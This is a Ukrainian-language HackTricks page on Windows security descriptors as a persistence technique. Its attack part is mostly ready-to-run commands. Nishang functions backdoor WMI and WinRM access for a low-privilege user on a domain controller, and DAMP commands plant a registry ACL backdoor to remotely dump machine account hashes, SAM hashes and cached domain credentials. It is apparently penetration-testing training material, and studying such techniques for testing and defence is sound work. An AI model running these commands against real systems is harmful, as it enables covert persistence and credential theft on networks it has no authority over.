# <span class="translation-source-anchor" id="security-descriptors"></span>Дескриптори безпеки

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="security-descriptors-1"></span>Дескриптори безпеки

Дескриптори безпеки Windows містять SID власника, SID основної групи, дискреційний ACL (DACL), який контролює доступ, і системний ACL (SACL), що використовується переважно для аудиту. Мова визначення дескрипторів безпеки (SDDL) — це текстове представлення; рядок ACE має такий формат: `ace_type;ace_flags;rights;object_guid;inherit_object_guid;account_sid;`.<sup>[[1]](#references)[[4]](#references)</sup>

У дескрипторі безпеки зберігається інформація про те, кому належить захищений об’єкт і яким суб’єктам дозволено або заборонено певні права на нього. Якщо зловмисник може змінити DACL, він може надати суб’єкту з низькими привілеями права, для яких зазвичай потрібна роль адміністратора.

Завдяки цьому дескриптори з точковими змінами корисні для збереження доступу: обліковий запис залишається поза очевидними привілейованими групами, зберігаючи доступ до певного інтерфейсу керування. Перед тестуванням збережіть початковий дескриптор, щоб точно скасувати зміну.

### <span class="translation-source-anchor" id="access-to-wmi"></span>Доступ до WMI

Ви можете надати користувачеві доступ до **віддаленого виконання команд WMI** [**за допомогою цього**](https://github.com/samratashok/nishang/blob/master/Backdoors/Set-RemoteWMI.ps1)<sup>[[2]](#references)</sup>:

```bash
Set-RemoteWMI -UserName student1 -ComputerName dcorp-dc -Namespace 'root\cimv2' -Verbose
Set-RemoteWMI -UserName student1 -ComputerName dcorp-dc -Namespace 'root\cimv2' -Remove -Verbose # Remove
```

### <span class="translation-source-anchor" id="access-to-winrm"></span>Доступ до WinRM

Надайте користувачеві доступ до віддаленої кінцевої точки PowerShell/WinRM за допомогою функції Nishang `Set-RemotePSRemoting`:<sup>[[2]](#references)</sup>

```bash
Set-RemotePSRemoting -UserName student1 -ComputerName <remotehost> -Verbose
Set-RemotePSRemoting -UserName student1 -ComputerName <remotehost> -Remove #Remove
```

### <span class="translation-source-anchor" id="remote-access-to-hashes"></span>Віддалений доступ до хешів

DAMP може створити бекдор ACL реєстру, який згодом дає змогу віддалено отримувати хеш облікового запису комп’ютера, локальні хеші SAM і кешовані облікові дані домену. Надання цих вузько обмежених прав звичайному обліковому запису — особливо на контролері домену — забезпечує потужний механізм закріплення без членства у привілейованих групах.<sup>[[3]](#references)</sup>

```bash
# allows for the remote retrieval of a system's machine and local account hashes, as well as its domain cached credentials.
Add-RemoteRegBackdoor -ComputerName <remotehost> -Trustee student1 -Verbose

# Abuses the ACL backdoor set by Add-RemoteRegBackdoor to remotely retrieve the local machine account hash for the specified machine.
Get-RemoteMachineAccountHash -ComputerName <remotehost> -Verbose

# Abuses the ACL backdoor set by Add-RemoteRegBackdoor to remotely retrieve the local SAM account hashes for the specified machine.
Get-RemoteLocalAccountHash -ComputerName <remotehost> -Verbose

# Abuses the ACL backdoor set by Add-RemoteRegBackdoor to remotely retrieve the domain cached credentials for the specified machine.
Get-RemoteCachedCredential -ComputerName <remotehost> -Verbose
```

Перегляньте [**Silver Tickets**](silver-ticket.md), щоб дізнатися, як можна використати хеш облікового запису комп’ютера контролера домену.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Мова визначення дескрипторів безпеки - Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/secauthz/security-descriptor-definition-language)
- [2] [nishang - Set-RemoteWMI.ps1](https://github.com/samratashok/nishang/blob/master/Backdoors/Set-RemoteWMI.ps1)
- [3] [DAMP - Проєкт модифікації дискреційних ACL](https://github.com/HarmJ0y/DAMP)
- [4] [Microsoft Learn — формат рядка дескриптора безпеки](https://learn.microsoft.com/en-us/windows/win32/secauthz/security-descriptor-string-format)

{{#include ../../banners/hacktricks-training.md}}
